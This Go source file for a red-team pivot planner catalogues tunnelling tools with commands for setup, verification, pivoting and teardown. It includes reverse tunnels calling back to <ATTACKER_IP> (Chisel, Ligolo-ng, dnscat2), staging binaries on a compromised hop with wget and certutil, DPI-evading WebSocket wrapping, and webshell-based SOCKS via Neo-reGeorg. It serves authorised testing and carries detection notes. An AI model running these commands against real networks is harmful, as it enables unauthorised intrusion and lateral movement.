package raccroute

// The pivot TOOL catalogue — transcribed from benjitrapp.github.io/raccoon-route.
//
// WHAT THIS IS. The upstream page carries, per tool, four phases: how to get it in place
// (setup), how to tell whether it worked (verify), the command that actually makes the hop
// (nexthop), and variants worth knowing (reference). Before this file, a host hop in a drawn
// plan got ONE invented line per tool. That was the weakest part of the designer: it told an
// operator which tool to use and then left them to remember its flags, and it never said how
// to check that the tunnel was up.
//
// WHAT IT IS NOT. Transcription, not validation. These commands come from the upstream page
// (and, where noted, from the tools' own documentation); nothing in this repo runs them,
// pins their versions or checks their flags — the download URLs in particular name specific
// release tags that will go stale. Every step built from here is marked External.
//
// THE PLACEHOLDER RULE IS LOAD-BEARING HERE. Tokens the drawing cannot know — the operator's
// own address, a listening port, a password — are rendered as <ATTACKER_IP>, <LPORT>,
// <PASSWORD>. The manifest refuses to make a step with a <placeholder> clickable, so these
// stay a copy-and-edit, never a one-click. That is deliberate: a planner that guesses the
// operator's own address would hand over a command that silently connects somewhere else.

import (
	"sort"
	"strings"
)

type ToolPhase string

const (
	PhaseSetup     ToolPhase = "setup"
	PhaseVerify    ToolPhase = "verify"
	PhaseNextHop   ToolPhase = "nexthop"
	PhaseReference ToolPhase = "reference"
	// PhaseTeardown is this planner's own addition, not the upstream page's. Two tools in
	// here leave CONFIGURATION rather than a process (netsh portproxy survives a reboot,
	// iptables nat rules survive until flushed), so "I closed my terminal" removes nothing.
	// The teardown list and the artefact list are the same list.
	PhaseTeardown ToolPhase = "teardown"
)

// ToolLine is one line of a phase: a command or a comment. The comments are kept because in
// several of these the comment IS the instruction ("GatewayPorts yes — required for remote
// forward binding 0.0.0.0").
type ToolLine struct {
	Comment bool   `json:"comment"`
	Text    string `json:"text"`
}

// PivotTool is one tunnelling tool.
type PivotTool struct {
	Key  string   `json:"key"`
	Name string   `json:"name"`
	OS   []string `json:"os"` // which hop OS it is usable from: linux, windows, any
	// Why is the one-line reason to pick this one over the others.
	Why string `json:"why"`
	// Artefact is what it leaves on the hop. This is the planner's own addition, not the
	// upstream page's: the designer exists to contrast these with a rascal hop, which leaves
	// none of them because it is already the thing dialling out.
	Artefact string                   `json:"artefact"`
	Phases   map[ToolPhase][]ToolLine `json:"phases"`
}

func cmdline(s string) ToolLine     { return ToolLine{Text: s} }
func commentLine(s string) ToolLine { return ToolLine{Comment: true, Text: s} }

var pivotTools = []PivotTool{
	{
		Key: ProtoSSH, Name: "SSH", OS: []string{"linux", "macos", "bsd"},
		Why: "Already installed, already allowed, and leaves no new binary. The quietest of the " +
			"external options when credentials exist.",
		Artefact: "an auth log entry on EVERY hop in the chain, plus a live sshd session; -D opens " +
			"a local listener on your side only.",
		Phases: map[ToolPhase][]ToolLine{
			PhaseSetup: {
				commentLine("# sshd on the hop must permit forwarding — /etc/ssh/sshd_config:"),
				commentLine("#   AllowTcpForwarding yes"),
				commentLine("#   GatewayPorts yes     (only needed to bind a remote forward to 0.0.0.0)"),
				commentLine("# Attacker side: proxychains, dynamic_chain so one dead hop is not fatal"),
				cmdline(`sudo sed -i "s/^strict_chain/#strict_chain/" /etc/proxychains4.conf`),
				cmdline(`sudo sed -i "s/^#dynamic_chain/dynamic_chain/" /etc/proxychains4.conf`),
				commentLine("# proxy_dns resolves names through the tunnel instead of leaking them locally:"),
				cmdline(`sudo sed -i "s/^#proxy_dns/proxy_dns/" /etc/proxychains4.conf`),
				cmdline(`echo "socks5 127.0.0.1 <LPORT>" | sudo tee -a /etc/proxychains4.conf`),
				commentLine("# Multi-hop: each -D with -J already reaches its full depth — list ONLY the"),
				commentLine("# deepest SOCKS port in proxychains. Stacking them chains nothing."),
			},
			PhaseVerify: {
				cmdline(`ssh -o ConnectTimeout=5 USER@PIVOT_IP "echo tunnel OK"`),
				cmdline("ss -tlnp | grep :<LPORT>"),
			},
			PhaseNextHop: {
				commentLine("# Dynamic SOCKS through this hop"),
				cmdline("ssh -D 127.0.0.1:<LPORT> -N -f USER@PIVOT_IP"),
				commentLine("# Second hop: -J reaches the next network, no stacking needed"),
				cmdline("ssh -D 127.0.0.1:<LPORT2> -N -f -J USER@PIVOT_IP USER@NEXT_HOP_IP"),
				commentLine("# TCP only through a SOCKS proxy — no ICMP, so -Pn and -sT are mandatory"),
				cmdline("proxychains nmap -sT -Pn -p <RPORT> TARGET_IP"),
			},
			PhaseReference: {
				commentLine("# Local forward: expose one remote service on your side"),
				cmdline("ssh -L <LPORT>:TARGET_IP:<RPORT> USER@PIVOT_IP"),
				commentLine("# Remote forward: expose YOUR service on the hop (needs GatewayPorts yes)"),
				cmdline("ssh -R 0.0.0.0:<LPORT>:127.0.0.1:<RPORT> USER@PIVOT_IP"),
			},
			PhaseTeardown: {
				commentLine("# -f backgrounded it, so it is still there:"),
				cmdline("pkill -f 'ssh -D 127.0.0.1:<LPORT>'"),
				commentLine("# and undo the proxychains edit if you made one:"),
				cmdline("sudo cp /etc/proxychains4.conf.bak /etc/proxychains4.conf"),
			},
		},
	},
	{
		Key: ProtoChisel, Name: "Chisel", OS: []string{"linux", "windows", "macos"},
		Why: "A reverse SOCKS tunnel: the hop dials back to you, which is what makes it work " +
			"through egress filtering when nothing inbound is allowed.",
		Artefact: "a staged binary on disk and a long-lived outbound connection from the hop — " +
			"the two artefacts a rascal does not add, because it IS the thing dialling out.",
		Phases: map[ToolPhase][]ToolLine{
			PhaseSetup: {
				commentLine("# Stage the client on the hop (release tag goes stale — check for current)"),
				cmdline("wget https://github.com/jpillora/chisel/releases/download/v1.9.1/chisel_linux_amd64.gz"),
				cmdline("gunzip chisel_linux_amd64.gz && chmod +x chisel_linux_amd64"),
			},
			PhaseVerify: {
				cmdline("./chisel_linux_amd64 --version"),
				commentLine("# After both halves are up, the SOCKS port must be listening on YOUR side:"),
				cmdline("ss -tlnp | grep :1080"),
			},
			PhaseNextHop: {
				commentLine("# Attacker (server) — reverse listener"),
				cmdline("chisel server -p <LPORT> --reverse"),
				commentLine("# Hop (client) — hands you a SOCKS proxy over that connection"),
				cmdline("./chisel_linux_amd64 client <ATTACKER_IP>:<LPORT> R:socks"),
			},
			PhaseReference: {
				commentLine("# Single reverse port forward instead of a whole SOCKS proxy"),
				cmdline("./chisel_linux_amd64 client <ATTACKER_IP>:<LPORT> R:<RPORT>:TARGET_IP:<RPORT>"),
			},
			PhaseTeardown: {
				cmdline("pkill -f 'chisel server'          # your side"),
				commentLine("# on the hop: kill the client and remove the staged binary"),
				cmdline("pkill -f 'chisel_linux_amd64'; rm -f chisel_linux_amd64"),
			},
		},
	},
	{
		Key: ProtoLigolo, Name: "Ligolo-ng", OS: []string{"linux", "windows"},
		Why: "A TUN interface on your side, so your tools route into the target subnet with no " +
			"proxy awareness at all — ICMP and UDP included, which SOCKS cannot carry.",
		Artefact: "an agent binary on the hop, an outbound TLS connection, and a tun device plus " +
			"a route on YOUR box. The most convenient of these and the loudest.",
		Phases: map[ToolPhase][]ToolLine{
			PhaseSetup: {
				commentLine("# Attacker: a tun interface for ligolo to own"),
				cmdline("sudo ip tuntap add user $(whoami) mode tun ligolo"),
				cmdline("sudo ip link set ligolo up"),
				cmdline("./proxy -laddr 0.0.0.0:<LPORT> -selfcert"),
			},
			PhaseVerify: {
				cmdline("ip link show ligolo"),
				commentLine("# and in the proxy console: `session` must list the agent"),
			},
			PhaseNextHop: {
				commentLine("# Hop (agent) — -ignore-cert only because -selfcert above is self-signed"),
				cmdline("./agent -connect <ATTACKER_IP>:<LPORT> -ignore-cert"),
				commentLine("# In the ligolo console: pick the session, read its interfaces, route to them"),
				cmdline("session"),
				cmdline("ifconfig"),
				cmdline("sudo ip r add TARGET_SUBNET dev ligolo"),
				cmdline("start"),
			},
			PhaseReference: {
				commentLine("# Expose a port of YOURS to the hop's network (reverse)"),
				cmdline("listener_add --addr 0.0.0.0:<LPORT> --to 127.0.0.1:<RPORT> --tcp"),
			},
			PhaseTeardown: {
				commentLine("# on the hop:"),
				cmdline("pkill -f './agent -connect'; rm -f ./agent"),
				commentLine("# on YOUR side the route and the tun device persist:"),
				cmdline("sudo ip r del TARGET_SUBNET dev ligolo"),
				cmdline("sudo ip link set ligolo down; sudo ip tuntap del mode tun ligolo"),
			},
		},
	},
	{
		Key: ProtoSSHuttle, Name: "SSHuttle", OS: []string{"linux", "macos", "bsd"},
		Why: "VPN-over-ssh for a whole subnet: no agent on the hop and no listener, which makes " +
			"it the quietest external option — if python exists on the far side.",
		Artefact: "an ssh session in the hop's auth log and iptables rules on YOUR machine " +
			"(it needs root locally, not remotely).",
		Phases: map[ToolPhase][]ToolLine{
			PhaseSetup: {
				commentLine("# Needs root on the ATTACKER and python on the hop. Nothing is uploaded."),
				cmdline("sshuttle -vvr USER@PIVOT_IP TARGET_SUBNET"),
			},
			PhaseVerify: {
				cmdline("ping -c1 TARGET_IP"),
				commentLine("# sshuttle carries ICMP, so a ping actually means something here —"),
				commentLine("# through a SOCKS proxy it would not."),
			},
			PhaseNextHop: {
				cmdline("sshuttle -vvr USER@PIVOT_IP TARGET_SUBNET"),
				commentLine("# With a key instead of a password:"),
				cmdline(`sshuttle -vvr USER@PIVOT_IP --ssh-cmd "ssh -i ~/.ssh/id_rsa" TARGET_SUBNET`),
			},
			PhaseReference: {
				commentLine("# Also push DNS through the tunnel (otherwise names resolve locally):"),
				cmdline("sshuttle -vvr USER@PIVOT_IP --dns TARGET_SUBNET"),
			},
			PhaseTeardown: {
				commentLine("# sshuttle's iptables rules are on YOUR machine; Ctrl-C removes them,"),
				commentLine("# but a killed process can leave them behind — check:"),
				cmdline("sudo iptables -t nat -L sshuttle-12300 -n 2>/dev/null || echo clean"),
			},
		},
	},
	{
		Key: ProtoSocat, Name: "socat", OS: []string{"linux", "macos", "bsd"},
		Why: "One forwarded port and nothing else. Use it when you want exactly one service and " +
			"no general-purpose proxy sitting on the host.",
		Artefact: "a listening port on the hop that answers to anyone who finds it — the forward " +
			"is unauthenticated.",
		Phases: map[ToolPhase][]ToolLine{
			PhaseSetup: {
				cmdline("which socat || apt install -y socat"),
			},
			PhaseVerify: {
				cmdline("socat -V"),
				cmdline("ss -tlnp | grep :<LPORT>"),
			},
			PhaseNextHop: {
				commentLine("# Hop listens on <LPORT> and forwards to the target"),
				cmdline("socat TCP-LISTEN:<LPORT>,fork TCP:TARGET_IP:<RPORT> &"),
			},
			PhaseReference: {
				commentLine("# Translate IPv4 to IPv6 (useful where only v6 reaches the target)"),
				cmdline("socat TCP-LISTEN:<LPORT>,fork TCP6:[TARGET_IPV6]:<RPORT> &"),
			},
			PhaseTeardown: {
				cmdline("pkill -f 'socat TCP-LISTEN:<LPORT>'"),
			},
		},
	},
	{
		Key: "iptables", Name: "iptables DNAT", OS: []string{"linux"},
		Why: "Kernel-level redirection on a hop you already own as root: no process to spot in a " +
			"process list, because there is no process.",
		Artefact: "a nat table entry that survives until flushed (and a reboot, if someone saved " +
			"it) plus ip_forward switched on — a configuration change, not a running tool.",
		Phases: map[ToolPhase][]ToolLine{
			PhaseSetup: {
				cmdline("echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward"),
			},
			PhaseVerify: {
				cmdline("iptables -t nat -L -n"),
			},
			PhaseNextHop: {
				commentLine("# Redirect traffic arriving on the hop to the target"),
				cmdline("iptables -t nat -A PREROUTING -i <IFACE> -p tcp --dport <LPORT> -j DNAT --to-destination TARGET_IP:<RPORT>"),
				cmdline("iptables -t nat -A POSTROUTING -o <IFACE> -j MASQUERADE"),
			},
			PhaseReference: {
				commentLine("# Same-host port redirect, no second host involved"),
				cmdline("iptables -t nat -A PREROUTING -p tcp --dport <LPORT> -j REDIRECT --to-port <RPORT>"),
			},
			PhaseTeardown: {
				commentLine("# These rules PERSIST until flushed. Delete the exact ones you added —"),
				commentLine("# -F flushes the whole table, including rules that were there before you."),
				cmdline("iptables -t nat -D PREROUTING -i <IFACE> -p tcp --dport <LPORT> -j DNAT --to-destination TARGET_IP:<RPORT>"),
				cmdline("iptables -t nat -D POSTROUTING -o <IFACE> -j MASQUERADE"),
				commentLine("# and put ip_forward back if it was off before you:"),
				cmdline("echo 0 | sudo tee /proc/sys/net/ipv4/ip_forward"),
			},
		},
	},
	{
		Key: "netsh", Name: "netsh portproxy", OS: []string{"windows"},
		Why: "Living-off-the-land on Windows: built in everywhere, nothing uploaded. The default " +
			"choice for a Windows hop.",
		Artefact: "a PERSISTENT portproxy entry (it survives reboots) and a firewall rule if you " +
			"add one — the untidiest artefact in this list, and the easiest to forget.",
		Phases: map[ToolPhase][]ToolLine{
			PhaseSetup: {
				commentLine("# Administrator required. IP forwarding must be on:"),
				cmdline("Set-NetIPInterface -Forwarding Enabled"),
			},
			PhaseVerify: {
				cmdline("netsh interface portproxy show all"),
				cmdline("Get-NetTCPConnection -State Listen -LocalPort <LPORT>"),
			},
			PhaseNextHop: {
				cmdline("netsh interface portproxy add v4tov4 listenport=<LPORT> listenaddress=0.0.0.0 connectport=<RPORT> connectaddress=TARGET_IP"),
				commentLine("# Only if the host firewall would drop it:"),
				cmdline(`netsh advfirewall firewall add rule name="<RULE>" dir=in action=allow protocol=tcp localport=<LPORT>`),
			},
			PhaseReference: {
				commentLine("# CLEAN UP — this is the one that stays behind:"),
				cmdline("netsh interface portproxy delete v4tov4 listenport=<LPORT> listenaddress=0.0.0.0"),
				cmdline(`netsh advfirewall firewall delete rule name="<RULE>"`),
			},
			PhaseTeardown: {
				commentLine("# THE PORTPROXY ENTRY SURVIVES A REBOOT. This is the artefact most often left:"),
				cmdline("netsh interface portproxy delete v4tov4 listenport=<LPORT> listenaddress=0.0.0.0"),
				cmdline("netsh advfirewall firewall delete rule name=\"<RULE>\""),
				commentLine("# verify it is gone — an empty table is the only acceptable answer:"),
				cmdline("netsh interface portproxy show all"),
			},
		},
	},
	{
		Key: "gost", Name: "gost", OS: []string{"linux", "windows", "macos"},
		Why: "One static binary that speaks SOCKS5, HTTP, TLS, WebSocket, KCP and QUIC — the " +
			"option when the egress path inspects protocols rather than ports.",
		Artefact: "a staged binary and whatever listener you asked for; a WebSocket transport " +
			"looks like web traffic on the wire but is still an outbound tunnel.",
		Phases: map[ToolPhase][]ToolLine{
			PhaseSetup: {
				commentLine("# Single binary, no dependencies (release tag goes stale)"),
				cmdline("wget https://github.com/ginuerzh/gost/releases/download/v2.11.5/gost-linux-amd64-2.11.5.gz"),
				cmdline("gunzip gost-linux-amd64-2.11.5.gz && chmod +x gost-linux-amd64-2.11.5"),
			},
			PhaseVerify: {
				cmdline("./gost -V"),
			},
			PhaseNextHop: {
				commentLine("# SOCKS5 on the hop"),
				cmdline("./gost -L=socks5://:<LPORT>"),
				commentLine("# Or one port forward instead"),
				cmdline("./gost -L=tcp://:<LPORT>/TARGET_IP:<RPORT>"),
			},
			PhaseReference: {
				commentLine("# Chain through a further proxy, or wrap SOCKS in WebSocket for DPI"),
				cmdline("./gost -L=:<LPORT> -F=socks5://NEXT_HOP_IP:<RPORT>"),
				cmdline("./gost -L=socks5://:<LPORT> -F=ws://<ATTACKER_IP>:<RPORT>"),
			},
			PhaseTeardown: {
				cmdline("pkill -f 'gost -L='; rm -f ./gost-linux-amd64-*"),
			},
		},
	},
	{
		Key: "plink", Name: "plink.exe", OS: []string{"windows"},
		Why: "PuTTY's CLI ssh client: the way a WINDOWS hop opens an ssh tunnel when no OpenSSH " +
			"client is present.",
		Artefact: "an uploaded signed-but-unexpected binary, plus the same auth log entry on " +
			"whatever it logs into. -batch with -pw puts a password on the command line.",
		Phases: map[ToolPhase][]ToolLine{
			PhaseSetup: {
				commentLine("# Download on the hop, or bring it through a channel you already have"),
				cmdline("certutil -urlcache -split -f https://the.earth.li/~sgtatham/putty/latest/w64/plink.exe plink.exe"),
			},
			PhaseVerify: {
				cmdline("plink.exe -V"),
			},
			PhaseNextHop: {
				commentLine("# Dynamic SOCKS from the Windows hop"),
				cmdline("plink.exe -D 127.0.0.1:<LPORT> -N -ssh USER@PIVOT_IP"),
				commentLine("# Non-interactive — note that -pw leaves the password in the process list"),
				cmdline("echo y | plink.exe -ssh -D <LPORT> -N -batch -pw <PASSWORD> USER@PIVOT_IP"),
			},
			PhaseReference: {
				commentLine("# Local / remote forwards"),
				cmdline("plink.exe -L <LPORT>:TARGET_IP:<RPORT> USER@PIVOT_IP"),
				cmdline("plink.exe -R 0.0.0.0:<LPORT>:127.0.0.1:<RPORT> USER@PIVOT_IP"),
			},
			PhaseTeardown: {
				commentLine("# kill the tunnel and remove the uploaded binary:"),
				cmdline("taskkill /F /IM plink.exe"),
				cmdline("del plink.exe"),
				commentLine("# and if you used -pw, that password is in the host's process history."),
			},
		},
	},
	{
		Key: "dnscat2", Name: "dnscat2", OS: []string{"linux", "windows"},
		Why: "A tunnel over DNS, for a hop where port 53 is the ONLY thing that leaves. Slow, and " +
			"the last resort for exactly that reason.",
		Artefact: "a high volume of long, high-entropy subdomain queries — the loudest thing in " +
			"this catalogue for anyone who looks at DNS logs at all.",
		Phases: map[ToolPhase][]ToolLine{
			PhaseSetup: {
				commentLine("# Needs a domain whose NS record points at your server (test mode aside)"),
				cmdline("git clone https://github.com/iagox86/dnscat2.git"),
				cmdline("cd dnscat2/server && gem install bundler && bundle install"),
				cmdline("cd dnscat2/client && make"),
			},
			PhaseVerify: {
				cmdline("ruby dnscat2.rb --help"),
				cmdline("./dnscat --help"),
			},
			PhaseNextHop: {
				commentLine("# [attacker] --security=open is cleartext: only for a lab"),
				cmdline(`ruby dnscat2.rb --dns "domain=<YOUR_DOMAIN>,host=0.0.0.0"`),
				commentLine("# [hop] dial back over DNS"),
				cmdline(`./dnscat --dns "domain=<YOUR_DOMAIN>,server=<ATTACKER_IP>"`),
				commentLine("# then, in the server console, forward a port through the session"),
				cmdline("session -i 1"),
				cmdline("listen 127.0.0.1:<LPORT> TARGET_IP:<RPORT>"),
			},
			PhaseReference: {
				commentLine("# Detection note (ours): this is what every DNS-tunnel detection in"),
				commentLine("# detection/sigma looks for. Expect to be caught where DNS is monitored."),
			},
			PhaseTeardown: {
				cmdline("pkill -f './dnscat'; rm -f ./dnscat"),
				commentLine("# the DNS queries are already in the resolver's logs — nothing removes those."),
			},
		},
	},
	{
		Key: "neoregeorg", Name: "Neo-reGeorg", OS: []string{"linux", "windows"},
		Why: "SOCKS through a WEBSHELL: no binary on the hop and no new outbound connection — the " +
			"option when the hop is a web server you already have code execution on.",
		Artefact: "a webshell file in the web root and a stream of POSTs to it in the access log; " +
			"the tunnel rides the server's existing listener instead of opening one.",
		Phases: map[ToolPhase][]ToolLine{
			PhaseSetup: {
				cmdline("git clone https://github.com/L-codes/Neo-reGeorg.git"),
				cmdline("python3 neoreg.py generate -k <PASSWORD>"),
				commentLine("# Upload the one matching the stack: .php / .aspx (IIS) / .jsp (Tomcat) / .go"),
			},
			PhaseVerify: {
				cmdline("curl -s http://TARGET_IP/<TUNNEL_PATH> | head"),
			},
			PhaseNextHop: {
				commentLine("# [attacker] connect to the webshell; a local SOCKS5 appears"),
				cmdline("python3 neoreg.py -k <PASSWORD> -u http://TARGET_IP/<TUNNEL_PATH>"),
				cmdline("proxychains nmap -sT -Pn -p <RPORT> TARGET_IP"),
			},
			PhaseReference: {
				commentLine("# Detection note (ours): detection/sigma's webshell rules key on exactly"),
				commentLine("# this — a web process with an unusual child or an unusual POST pattern."),
			},
			PhaseTeardown: {
				commentLine("# THE WEBSHELL IS THE ARTEFACT. Remove it from the web root:"),
				cmdline("rm -f /var/www/html/<TUNNEL_PATH>"),
				commentLine("# the access log entries remain, with your source address in them."),
			},
		},
	},
}

// PivotTools returns the catalogue.
func PivotTools() []PivotTool { return pivotTools }

// ToolByKey looks a tool up.
func ToolByKey(key string) (PivotTool, bool) {
	key = strings.ToLower(strings.TrimSpace(key))
	for _, t := range pivotTools {
		if t.Key == key {
			return t, true
		}
	}
	return PivotTool{}, false
}

// ToolsForOS returns the tools usable from a hop running that OS. An unknown OS returns
// everything rather than nothing: the designer must not hide the only applicable tool
// because a node's os field was left blank.
func ToolsForOS(os string) []PivotTool {
	os = strings.ToLower(strings.TrimSpace(os))
	if os == "" || os == "unknown" {
		return pivotTools
	}
	var out []PivotTool
	for _, t := range pivotTools {
		for _, o := range t.OS {
			if o == os || o == "any" {
				out = append(out, t)
				break
			}
		}
	}
	if len(out) == 0 {
		return pivotTools
	}
	return out
}

// ToolSubst carries what the DRAWING knows. Anything absent stays a placeholder, which is
// what keeps the manifest from offering a one-click on a command that would connect to the
// wrong place.
type ToolSubst struct {
	PivotIP      string
	PivotUser    string
	PivotIface   string
	TargetIP     string
	TargetPort   string
	TargetSubnet string
	NextHopIP    string
}

// Render fills a phase with what the drawing knows and leaves the rest visibly unfilled.
func (t PivotTool) Render(phase ToolPhase, s ToolSubst) []ToolLine {
	lines := t.Phases[phase]
	out := make([]ToolLine, 0, len(lines))
	for _, l := range lines {
		out = append(out, ToolLine{Comment: l.Comment, Text: substTool(l.Text, s)})
	}
	return out
}

func substTool(text string, s ToolSubst) string {
	rep := []struct{ from, to string }{
		{"PIVOT_IP", s.PivotIP},
		{"USER@", nonEmpty(s.PivotUser, "<USER>") + "@"},
		{"TARGET_SUBNET", s.TargetSubnet},
		{"TARGET_IPV6", ""}, // never guessed: a v6 address is not derivable from a v4 one
		{"TARGET_IP", s.TargetIP},
		{"NEXT_HOP_IP", s.NextHopIP},
		{"<IFACE>", s.PivotIface},
		{"<RPORT>", s.TargetPort},
	}
	for _, r := range rep {
		if r.to == "" {
			// Unknown stays visibly unknown. Bare tokens become <TOKEN> so the manifest's
			// placeholder rule catches them too.
			if !strings.HasPrefix(r.from, "<") && r.from != "USER@" {
				text = strings.ReplaceAll(text, r.from, "<"+r.from+">")
			}
			continue
		}
		text = strings.ReplaceAll(text, r.from, r.to)
	}
	return text
}

func nonEmpty(s, alt string) string {
	if strings.TrimSpace(s) == "" {
		return alt
	}
	return s
}

// ToolPhaseText renders a whole phase as a command block, for a plan step.
func ToolPhaseText(t PivotTool, phase ToolPhase, s ToolSubst) string {
	var b strings.Builder
	for i, l := range t.Render(phase, s) {
		if i > 0 {
			b.WriteString("\n")
		}
		b.WriteString(l.Text)
	}
	return b.String()
}

// ToolKeys is the sorted key list, for help text and tests.
func ToolKeys() []string {
	out := make([]string, 0, len(pivotTools))
	for _, t := range pivotTools {
		out = append(out, t.Key)
	}
	sort.Strings(out)
	return out
}
